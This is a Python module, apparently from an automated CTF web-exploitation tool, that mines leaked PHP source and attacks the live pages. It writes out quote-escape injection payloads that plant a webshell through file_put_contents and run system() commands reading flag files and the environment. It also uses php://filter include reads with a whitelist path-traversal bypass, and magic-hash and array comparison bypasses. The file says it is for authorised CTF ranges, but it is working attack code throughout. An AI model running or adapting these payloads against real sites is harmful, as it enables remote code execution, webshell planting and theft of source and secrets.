# -*- coding: utf-8 -*-
"""模块: 源码求解 (SrcSolveScanner)。

两条求解通道, 每个响应都过 flag 识别, 出 flag 即上报停机:
  1. 源码驱动: 消费 read 模块收集的 ctx.sources, 用 phpinspect 提取
     用户输入参与的校验条件, 按 PHP 类型混淆语义推导绕过值并回放:
     松散比较 intval 语义 / magic hash / strcmp 数组绕过。
     回放目标: 泄露文件剥备份后缀的活页面(优先) + 站点根 + 原路径。
  2. 无源码 hash 面探测: 页面/响应头提到 md5/sha 时, 对表单参数与
     常见校验参数名打 magic-hash 明文表 + 成对参数数组绕过值,
     并跟随 location.replace('...') 链页逐关推进。
仅用于授权 CTF 比赛 / 教育练习靶场。
"""

from __future__ import annotations

import re
import uuid
from typing import Dict, List, Tuple
from urllib.parse import urljoin, urlparse, urlunparse

import requests

from ..ctx import Ctx
from ..flags import b64_decode_blobs, find_flags
from ..htmlparse import TOKEN_RE, parse_forms
from ..phpinspect import (MAGIC_HASHES, extract_filewrite,
                          extract_puzzles, puzzle_candidates)

# 剥掉这些后缀就是活页面(index.php.bak → index.php)
BACKUP_SUFFIXES = (".phps", ".bak", ".swp", ".swo", ".old", ".orig",
                   ".save", ".copy", ".tmp", ".dist", ".inc", "~",
                   ".1", ".2", ".txt")
LIVE_EXTS = (".php", ".asp", ".aspx", ".jsp", ".html")

# hash 面探测: 页面/头提到摘要算法才值得打 magic-hash 值(免盲轰)
HASH_HINT_RE = re.compile(r"\bmd5\b|\bsha1\b|\bsha-?256\b|哈希|摘要", re.I)
# JS 跳转链页: location.replace('./next.php')
REPLACE_RE = re.compile(r"location\.replace\(['\"]([^'\"]+)['\"]\)")
# 成对校验参数(两值要求"不相等但哈希相等"那类题)
PAIR_PARAM_NAMES = [("a", "b"), ("param1", "param2"), ("v1", "v2"),
                    ("x", "y"), ("c", "d")]
# 0e 摘要明文对(md5(x) 与 md5(y) 都是 0e... → 松散比较相等)
MAGIC_PAIRS = [("QNKCDZO", "240610708"), ("240610708", "aabg7XSs"),
               ("s878926199a", "s214587387a")]

# 文件写入代码注入: 用户输入被引号拼进 file_put_contents 写入的 .php。
# 四种逃逸形态都试(拼接上下文/闭合数组/双引号上下文), 命令先标记后升级
FW_ESCAPES = [
    "Q'.system('CMD').'Q",
    "Q';system('CMD');//",
    'Q".system(\'CMD\')."Q',
    'Q";system(\'CMD\');//',
]
FW_CMDS = ["echo MARK", "cat /flag /flag.txt /f* 2>/dev/null", "env"]
SHELL_NAME_RE = re.compile(r"[A-Za-z0-9_\-./]{3,80}\.php")


class SrcSolveScanner:
    name = "srcsolve"
    label = "源码求解"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg

    def run(self) -> None:
        if self.ctx.sources:
            self._solve_from_sources()
            if not self.ctx.stopped:
                self._filewrite_escape()
        if not self.ctx.stopped:
            self._hash_hint_probe()

    # ---------- 文件写入代码注入 ----------
    def _filewrite_escape(self) -> None:
        """file_put_contents + 引号拼接输入 → 引号逃逸写马 → 访问触发。"""
        mark = "fw" + uuid.uuid4().hex[:6]
        for url, body in list(self.ctx.sources.items()):
            if self.ctx.stopped:
                return
            faces = extract_filewrite(body)
            if not faces:
                continue
            self.log.info(f"文件写入注入面: {url} ({len(faces)} 个输入参数)")
            for method, param, _q in faces[:4]:
                for u in self._live_urls(url):
                    if self.ctx.stopped:
                        return
                    shell_url = self._fw_probe(u, method, param, mark)
                    if not shell_url:
                        continue
                    self._fw_escalate(u, shell_url, method, param, mark)
                    return

    def _fw_send(self, url: str, method: str, param: str, value: str):
        try:
            if method == "POST":
                return self.ctx.post(url, data={param: value})
            return self.ctx.get(url, params={param: value})
        except requests.RequestException:
            return None

    def _fw_probe(self, url: str, method: str, param: str, mark: str):
        """四形态 × echo 标记, 响应里挑出写入的 .php 名再访问验活。"""
        page_name = (urlparse(url).path or "/").rsplit("/", 1)[-1]
        for esc in FW_ESCAPES:
            payload = esc.replace("CMD", f"echo {mark}")
            r = self._fw_send(url, method, param, payload)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, f"filewrite {method} {url} {param}")
            names = [n for n in SHELL_NAME_RE.findall(text)
                     if n != page_name and mark not in n]
            for name in dict.fromkeys(names[:3]):
                shell_url = urljoin(url, name)
                r2 = self._fw_send(shell_url, "GET", "x", "1") \
                    if method != "POST" else self._try_get(shell_url)
                if r2 is not None and mark in (r2.text or ""):
                    self.ctx.add_finding(
                        self.label, "rce",
                        f"文件写入引号逃逸写活马: {shell_url} (入口 {param})",
                        payload=payload, key=f"{self.label}:{shell_url}")
                    self.log.ok(f"写入 shell 验活: {shell_url}")
                    return shell_url
        return None

    def _try_get(self, url: str):
        try:
            return self.ctx.get(url)
        except requests.RequestException:
            return None

    def _fw_escalate(self, base: str, shell_url: str,
                     method: str, param: str, mark: str) -> None:
        """活马基础上重写一条升级命令的马再访问读 flag。"""
        for esc in FW_ESCAPES[:2]:
            for cmd in FW_CMDS[1:]:
                payload = esc.replace("CMD", cmd)
                r = self._fw_send(base, method, param, payload)
                if r is None:
                    continue
                text = r.text or ""
                page_name = (urlparse(base).path or "/").rsplit("/", 1)[-1]
                names = [n for n in SHELL_NAME_RE.findall(text)
                         if n != page_name]
                for name in dict.fromkeys(names[:2]):
                    u2 = urljoin(base, name)
                    r2 = self._try_get(u2)
                    if r2 is not None:
                        self.ctx.feed(r2.text or "", f"filewrite shell {cmd}")
                        found = find_flags(r2.text or "", self.cfg.flag_policy)
                        if found:
                            for f in found:
                                self.ctx.add_flag(f, f"文件写入逃逸 {cmd}")
                            self.ctx.add_finding(
                                self.label, "flag",
                                f"文件写入引号逃逸读 flag: {param}",
                                payload=payload)
                            return
                self.ctx.feed(text, f"filewrite {method} {base} {param}")

    def _solve_from_sources(self) -> None:
        tried: set = set()          # (url, key, value) 全局去重: 同一条件常
        for url, body in list(self.ctx.sources.items()):   # 出现在多个源里
            if self.ctx.stopped:
                return
            if not any(m in body for m in ("$_GET", "$_POST",
                                           "$_REQUEST", "$_COOKIE")):
                continue
            puzzles = extract_puzzles(body)
            if not puzzles:
                continue
            self.log.info(f"源码条件求解: {url} 提取到 {len(puzzles)} 个校验条件")
            self._joint_chain(url, body, puzzles, tried)
            for pz in puzzles:
                self.ctx.add_finding(
                    self.label, "cond",
                    f"源码校验条件: {pz.desc()} @ {url}",
                    key=f"cond:{pz.param}:{pz.kind}:{pz.literal}:{pz.algo}")
                for value, reason, as_array in puzzle_candidates(pz):
                    for u in self._live_urls(url):
                        if self.ctx.stopped:
                            return
                        key = pz.param + "[]" if as_array else pz.param
                        if (u, key, value) in tried:
                            continue
                        tried.add((u, key, value))
                        try:
                            if pz.method == "POST":
                                r = self.ctx.post(u, data={key: value})
                            elif pz.method == "COOKIE":
                                r = self.ctx.get(u, cookies={pz.param: value})
                            else:
                                r = self.ctx.get(u, params={key: value})
                        except requests.RequestException:
                            continue
                        if r is None:
                            continue
                        text = r.text or ""
                        where = f"{pz.method} {u} {key}={value!r}"
                        self.ctx.feed(text, where)
                        found = find_flags(text, self.cfg.flag_policy)
                        if found:
                            for f in found:
                                self.ctx.add_flag(f, f"源码求解 {reason}")
                            self.ctx.add_finding(
                                self.label, "flag",
                                f"源码条件绕过出 flag: {pz.desc()} → {reason}",
                                payload=f"{key}={value}")
                            return
                        self._follow_chain(text, u)
                        self.log.detail(f"未命中: {where} ({reason})")

    # ---------- 多参数联合链 ----------
    # include 点候选: 源码语料里挖到的本地文件名(TOKEN_RE, 注释里的
    # "//useless.php" 是唯一线索) → 裸名 + php://filter 读源两个形态
    FILTER_PREFIX = "php://filter/convert.base64-encode/resource="
    # strstr 型白名单拒绝话术("only support woofers")→ 挖词加 <词>/../ 前缀
    REJECT_HINT_RE = re.compile(r"sorry|only\s+support|不允许|只支持|not\s+now", re.I)

    def _local_names(self, body: str, self_url: str) -> List[str]:
        """从源码挖本地 php 文件名(排除页面自身), 供 include 候选。"""
        page = (urlparse(self_url).path or "/").rsplit("/", 1)[-1]
        out: List[str] = []
        for tok in TOKEN_RE.findall(body or ""):
            tok = tok.lstrip("./")
            if tok == page or tok in out:
                continue
            out.append(tok)
        return out[:8]

    def _joint_chain(self, url: str, body: str, puzzles, tried: set) -> None:
        """多参数与条件联合回放(单一攻击点: 同 URL 的参数合取)。

        场景: file_get_contents 内容校验(data://) + include 包含点(filter 读
        本地文件) + unserialize(由 deser 模块接手, 经 ctx.cond_params 拿到
        前两个参数的已解值)。逐参数单打时 unserialize 永远走不到。
        """
        conds = {}
        for pz in puzzles:
            if pz.kind == "filecontent":
                for value, _r, _arr in puzzle_candidates(pz):
                    conds[pz.param] = value
                    break
        if not conds:
            return
        for u in self._live_urls(url):
            if self.ctx.stopped:
                return
            for p, v in conds.items():
                if (u, p, v) not in tried:
                    tried.add((u, p, v))
            r = self._send_joint(u, conds)
            if r is None:
                continue
            self.ctx.feed(r.text or "", f"joint {u} {conds}")
            self.ctx.set_cond_params(u, conds)      # 交接 deser 等后续模块
            # include 链: 带上内容校验参数一起回放, 读到的源码入语料
            for pz in puzzles:
                if pz.kind != "include":
                    continue
                self._include_chain(u, body, pz, conds, tried)

    def _send_joint(self, u: str, params: Dict[str, str]):
        try:
            return self.ctx.get(u, params=params)
        except requests.RequestException:
            return None

    def _include_chain(self, u: str, body: str, pz, conds, tried: set) -> None:
        for name in self._local_names(body, u):
            for cand in (self.FILTER_PREFIX + name, name):
                key = (u, pz.param, cand)
                if key in tried:
                    continue
                tried.add(key)
                params = dict(conds)
                params[pz.param] = cand
                r = self._send_joint(u, params)
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, f"joint include {u} {pz.param}={cand}")
                blobs = b64_decode_blobs(text)
                for blob in blobs:
                    if "<?php" in blob or "class " in blob:
                        self.ctx.add_source(name, blob)
                        self.log.ok(f"include 链读出源码: {name} ({len(blob)}B)")
                        # cond 注册裸名 include: filter 变体只回显源码不执行,
                        # 类定义不会被加载, 门后的 unserialize 仍然打不响
                        params_exec = dict(conds)
                        params_exec[pz.param] = name
                        self.ctx.set_cond_params(u, params_exec)
                        break
                if self.REJECT_HINT_RE.search(text):
                    # strstr 型白名单: 拒绝话术里挖词, <词>/../ 前缀过校验
                    noise = {"sorry", "currently", "only", "support", "here",
                             "cheer", "index", "php", "page", "please",
                             "visit", "welcome", "hello", "this", "that",
                             "with", "your", "file", "files", "upload"}
                    for word in dict.fromkeys(re.findall(r"[A-Za-z]{4,12}", text)):
                        if word.lower() in noise:
                            continue
                        wl = self.FILTER_PREFIX + word + "/../" + name
                        params2 = dict(conds)
                        params2[pz.param] = wl
                        r2 = self._send_joint(u, params2)
                        if r2 is None:
                            continue
                        self.ctx.feed(r2.text or "",
                                      f"joint include-bypass {u} {word}")
                        for blob in b64_decode_blobs(r2.text or ""):
                            if "<?php" in blob or "class " in blob:
                                self.ctx.add_source(name, blob)
                                self.ctx.set_cond_params(u, params2)
                                self.log.ok(f"白名单前缀绕过读出: {name} (词 {word})")
                                return

    # ---------- 无源码 hash 面探测 ----------
    def _follow_chain(self, text: str, base: str) -> List[str]:
        """JS location.replace 链页: 校验通过才会给出的下一关地址。"""
        out = []
        for nxt in REPLACE_RE.findall(text)[:2]:
            u = urljoin(base, nxt)
            out.append(u)
            self.log.detail(f"hash 面链页: {u}")
        return out

    def _hash_hint_probe(self) -> None:
        """无源码 md5/sha 校验面: 页面或响应头提到摘要算法时,
        对表单参数打 magic-hash 明文表, 对成对参数打数组绕过与 0e 明文对,
        沿 location.replace 链页逐关推进。"""
        home = self.ctx.cached(self.cfg.url)
        queue: List[str] = [self.cfg.url]
        seen: set = set()
        n = 0
        # 预算: 每个提示页 ~47 个探测(7 明文 + 40 成对), 链 3 页内要打得完
        while queue and n < 150 and not self.ctx.stopped:
            u = queue.pop(0)
            if u in seen:
                continue
            seen.add(u)
            r = self.ctx.cached(u) if u == self.cfg.url else self.ctx.get(u)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, u)
            queue += self._follow_chain(text, u)
            headers = getattr(r, "headers", None)
            hint_text = text + (str(dict(headers)) if headers else "")
            if not HASH_HINT_RE.search(hint_text):
                continue
            forms = parse_forms(text, u)
            jobs: List[Tuple[str, dict, str]] = []
            for form in forms:
                method = (form.method or "GET").upper()
                for k in form.fields:
                    if re.search(r"pass|pwd|pw$|key|token|answer|num", k, re.I):
                        for v in MAGIC_HASHES:
                            jobs.append((method, {k: v}, f"magic hash 明文 {k}"))
            for method in ("GET", "POST"):
                for ka, kb in PAIR_PARAM_NAMES:
                    jobs.append((method, {ka + "[]": "1", kb + "[]": "2"},
                                 f"数组绕过 {ka}[]/{kb}[]"))
                    for va, vb in MAGIC_PAIRS:
                        jobs.append((method, {ka: va, kb: vb},
                                     f"0e 明文对 {ka}/{kb}"))
            for method, data, reason in jobs:
                if self.ctx.stopped or n >= 150:
                    return
                n += 1
                try:
                    if method == "POST":
                        rr = self.ctx.post(u, data=data)
                    else:
                        rr = self.ctx.get(u, params=data)
                except requests.RequestException:
                    continue
                if rr is None:
                    continue
                t = rr.text or ""
                where = f"hash面 {u} {data}"
                self.ctx.feed(t, where)
                found = find_flags(t, self.cfg.flag_policy)
                if found:
                    for f in found:
                        self.ctx.add_flag(f, f"hash 面探测 {reason}")
                    self.ctx.add_finding(
                        self.label, "flag",
                        f"hash 校验面绕过出 flag: {reason} @ {u}",
                        payload=str(data))
                    return
                queue += self._follow_chain(t, u)
        if n:
            self.log.detail(f"hash 面探测 {n} 次未出 flag")

    def _live_urls(self, url: str) -> List[str]:
        """泄露文件的回放目标: 剥后缀活页面 → 站点根 → 原路径。"""
        p = urlparse(url)
        out: List[str] = []
        base = p.path
        for suf in BACKUP_SUFFIXES:
            if base.endswith(suf) and len(base) > len(suf):
                base = base[:-len(suf)]
                if base.endswith(LIVE_EXTS):
                    out.append(urlunparse(p._replace(path=base, query="")))
                else:
                    for ext in LIVE_EXTS[:1]:   # .php 优先, 其余命率低
                        out.append(urlunparse(
                            p._replace(path=base + ext, query="")))
                break
        out.append(urljoin(url, "/"))
        if not out or out[0] != urlunparse(p._replace(query="")):
            out.append(urlunparse(p._replace(query="")))
        return list(dict.fromkeys(out))
